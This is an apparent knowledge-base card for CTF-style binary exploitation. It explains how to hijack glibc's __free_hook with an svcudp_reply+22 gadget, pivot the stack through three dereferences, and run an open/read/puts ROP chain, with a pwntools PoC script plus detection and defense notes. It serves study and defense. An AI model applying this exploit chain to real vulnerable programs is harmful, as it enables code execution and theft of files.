---
id: binary-pwn-heap-freehook-svcudp-reply-leave-ret-stack-pivot-orw
title: __free_hook 接 svcudp_reply+22：三级解引用 [rdi+0x48]→[rbp+0x18]→[rax+0x28] 取 leave;ret 栈迁移 ORW
type: scenario
domain: binary
path: binary/pwn/heap
technique: freehook-svcudp-reply22-three-deref-leave-ret-pivot
tags:
- pwn
- heap
- glibc
- free-hook
- svcudp-reply
- stack-pivot
- rop
- orw
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1156
  verified_at: '2026-12-13T12:44:11+08:00'
  notes: 已对照原文全文及8张图片核对：free+170跳svcudp_reply+22、mov rbp,[rdi+0x48]、mov rax,[rbp+0x18]、call [rax+0x28]三级解引用、leave ret迁移与pop r14/pop r15清栈、open/read/puts回显flag均一致；dedup报告为new
url: /docs/binary/pwn/heap/binary-pwn-heap-freehook-svcudp-reply-leave-ret-stack-pivot-orw/
draft: false
kb_aliases:
- svcudp_reply 栈迁移
- svcudp_reply+22
- free_hook svcudp_reply
- 三级解引用栈迁移
- leave ret 栈迁移 gadget
- 无 setcontext 栈迁移
---

# 一句话结论

当 `__free_hook` 可写且 setcontext 路线受限时，可把 `__free_hook` 改成 `svcudp_reply+22`：free 时 `rdi` 指向被释放的受控堆块，该 gadget 依次做 `mov rbp,[rdi+0x48]`、`mov rax,[rbp+0x18]`、`call [rax+0x28]`，只要让 `[chunk+0x48]=__free_hook`、`[__free_hook+0x18]=rax_addr`、`[rax_addr+0x28]=leave;ret`，就能把 rsp 迁到 `__free_hook` 处事先布置的 ROP 链，执行 open/read/puts 读 flag；全程不需要伪造 ucontext、fpstate 指针或 bridge gadget。

# 原理

- **free 入口**：`__libc_free` 在 `__free_hook` 非空时调用 `hook(mem, RETURN_ADDRESS(0))`，`rdi = mem` 即被 free 的 chunk 用户指针，内容可控。
- **gadget 序列**：`svcudp_reply+22` 处的指令为 `push r15; push r14; mov r13,rsi; xor esi,esi; push r12; mov rbx,rdi; push rbp; sub rsp,0x18; mov rbp,[rdi+0x48]; mov rax,[rbp+0x18]; lea r12,[rbp+0x10]; mov dword [rbp+0x10],0; mov rdi,r12; call [rax+0x28]`。同函数 +26 起就是核心三条（`mov rbp,[rdi+0x48]; mov rax,[rbp+0x18]; ... call [rax+0x28]`）；+22 起多执行几条 push/sub，对 free_hook 入口无影响。
- **三级解引用构造**：
  - `[rdi+0x48]` → `rbp`：在被 free 的 chunk+0x48 放 `__free_hook`，于是 `rbp = __free_hook`（即 payload 起点）；
  - `[rbp+0x18]` → `rax`：在 `__free_hook+0x18` 放 `rax_addr`（payload 内某个地址）；
  - `call [rax+0x28]`：在 `rax_addr+0x28` 放 `leave; ret`。
- **栈迁移**：`leave` 令 `rsp = rbp = __free_hook` 并 `pop rbp`（消耗 payload[0]，即 `svcudp_reply+22` 本身），`ret` 跳到 `payload[1]`。payload[1] 放 `pop r14; pop r15; ret`，顺带弹掉 `payload[0x10]` 的垃圾与 `payload[0x18]` 的 rax_addr（这两格是构造三级解引用留下的占位），再 `ret` 到 `payload[0x20]` 的 `pop rdi; ret`，开始正常 ORW。
- **为什么需要这一步 pop 清栈**：gadget 在 `sub rsp,0x18` 与 `call` 时对原栈做了写/压栈，且在 `[rbp+0x10]` 写 0；`leave;ret` 后如果不跳过 +0x10/+0x18 两格，ROP 会把垃圾当成返回地址。用 `pop r14; pop r15; ret`（或任意两条 pop）正好跳过。
- **与 setcontext 的差异**：不需要 `ucontext` 的 fpstate/`__ssp`/sigmask 字段；但依赖该 libc 中 `svcudp_reply` 用 `rbp`（而非 `rbx`）承接 `[rdi+0x48]`——不同 libc 构建的寄存器选择可能不同，需先反汇编确认能否形成栈迁移。

# 触发条件

- glibc 保留可写 `__free_hook`（2.33 及以下或对应分支），且目标 libc 存在 `svcudp_reply` 上述 gadget（`mov rbp,[rdi+0x48]; mov rax,[rbp+0x18]; call [rax+0x28]`）。
- 已泄露 libc，具备任意分配/写（如 UAF + tcache poisoning）覆盖 `__free_hook`。
- 能控制被 free 的 chunk 内容（至少 +0x48 可写）与 `__free_hook` 起 0x100 字节的 payload 区，另有可放 `leave;ret` 的已知地址。
- 程序有可用的 ORW 条件（open/read/puts 或对应 syscall gadget），无需 execve。

# 利用步骤

1. 泄露 libc，确认 `svcudp_reply` 反汇编与 `+22` 偏移；解析 `__free_hook`、`open/read/puts`、`pop rdi/rsi/rdx; ret`、`leave; ret`、`pop r14; pop r15; ret`。
2. 把 `__free_hook` 覆盖为 `svcudp_reply+22`，并在其后布置 payload：`[+0]=svcudp_reply+22`（供 `pop rbp` 消耗）、`[+8]=pop r14;pop r15;ret`、`[+0x10]=垃圾`、`[+0x18]=rax_addr`、`[+0x20]=pop rdi;ret`，随后接 ORW 链。
3. 选定 `rax_addr = free_hook + 0xb0`，在 `rax_addr+0x28` 放 `leave; ret`；payload 用 0x00 补齐到 `rax_addr`。
4. 在 `payload+0x100` 放 `"./flag"` 作为 buf；布置另一个 chunk：`b'c'*0x48 + p64(__free_hook)`，使 `[chunk+0x48]=free_hook`。
5. `free(chunk)` 触发：free → `svcudp_reply+22` → `rbp=free_hook` → `rax=rax_addr` → `call [rax+0x28]` → `leave;ret` → ROP：`open(buf,0)` → `read(3,buf,0x100)` → `puts(buf)` 输出 flag。
6. gdb 在 `svcudp_reply+22`、`+30`、`+44`、`leave` 与 `open` 下断核对 rdi/rbp/rax 三级指针与栈迁移落点。

# PoC

```python
payload_addr = libc.sym['__free_hook']
buf_addr     = payload_addr + 0x100
rax_addr     = payload_addr + 0xb0

payload  = p64(libc.sym['svcudp_reply'] + 22)          # leave;ret 后 pop rbp 消耗
payload += p64(pop_r14_pop_r15_ret)                    # 跳过 +0x10/+0x18 两个占位
payload += b'a' * 8                                    # +0x10 垃圾
payload += p64(rax_addr)                               # +0x18 [rbp+0x18] -> rax
payload += p64(pop_rdi) + p64(buf_addr)
payload += p64(pop_rsi) + p64(0)
payload += p64(libc.sym['open'])
payload += p64(pop_rdi) + p64(3)
payload += p64(pop_rsi) + p64(buf_addr)
payload += p64(pop_rdx) + p64(0x100)
payload += p64(libc.sym['read'])
payload += p64(pop_rdi) + p64(buf_addr)
payload += p64(libc.sym['puts'])
payload  = payload.ljust(rax_addr - payload_addr, b'\x00')
payload += b'b' * 0x28
payload += p64(leave_ret)                              # *(rax_addr+0x28)
payload  = payload.ljust(0x100, b'\x00')
payload += b'./flag\x00'

edit(0, payload)                                        # 写满 __free_hook 起的 payload 区
edit(1, b'c' * 0x48 + p64(libc.sym['__free_hook']))     # [chunk+0x48] -> rbp
free(1)                                                 # 触发 svcudp_reply+22 栈迁移 -> ORW
```

# 变体与关联

- 同 gadget 的 FSOP 用法：[[binary-pwn-heap-house-of-apple2-chunk-header-svcudp-reply-xdr-ops-orw]]、[[binary-pwn-heap-malloc-assert-wfile-xsputn-apple2-wide-vtable-orw]]（把 `svcudp_reply+26/+0x1a` 填进 `_wide_vtable.__doallocate`，经 exit 的 `_IO_flush_all` 触发；本卡入口是 free_hook 直呼，不需要伪造 FILE）。
- free_hook 入口的其它迁移：[[binary-pwn-heap-freehook-setcontext61-bridge-orw]]（bridge gadget + setcontext+61）、[[binary-pwn-heap-house-of-yiqidangqian-setcontext-entry-orw]]（直呼 setcontext 入口）。
- 变体：清栈可用任意两条 pop 或 `add rsp,0x10; ret`；`leave;ret` 可换 `pop rsp; ret`（视可控内容）；`rax` 指向的槽位偏移 `+0x28` 由 gadget 固定（xdr_ops 的 `x_setpostn` 槽）。
- 边界：glibc 2.34+ 无 `__free_hook`；目标 libc 的 `svcudp_reply` 若用 `rbx` 承接 `[rdi+0x48]` 则无法据此栈迁移；CET/shadow stack 阻断 ROP；`rax_addr+0x28` 必须是可执行地址。

# 检测与防御

- 检测：`__free_hook` 被写成 `svcudp_reply` 附近偏移；堆块 +0x48 出现 `__free_hook` 地址；free 后 `leave` 指令执行且 rsp 变为 libc/堆上 payload 地址；随后 open/read/puts 序列。
- 防御：升级到移除 `__free_hook` 的 glibc（2.34+）；修复 UAF/任意写；启用 CET/shadow stack；对敏感文件访问做 seccomp/审计。
- 加固：监控 libc 函数指针区域与 `svcudp_reply` 等冷门函数的异常引用；生产环境关闭不必要的 RPC/svcudp 相关符号暴露面。
